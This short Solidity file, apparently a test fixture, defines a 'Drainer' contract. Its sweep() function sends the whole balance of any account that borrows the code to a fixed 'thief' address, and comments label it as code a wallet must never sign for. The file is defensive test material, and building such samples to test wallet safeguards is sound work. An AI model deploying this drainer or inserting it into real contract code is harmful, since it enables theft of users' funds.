// SPDX-License-Identifier: MIT
pragma solidity 0.8.39;

/// Test only: the kind of code a wallet must never sign for.
/// Anyone can make an account that borrows it send everything to one address.
contract Drainer {
    address payable private immutable thief;

    constructor(address payable thief_) {
        thief = thief_;
    }

    function sweep() external {
        (bool ok,) = thief.call{value: address(this).balance}("");
        require(ok);
    }
}
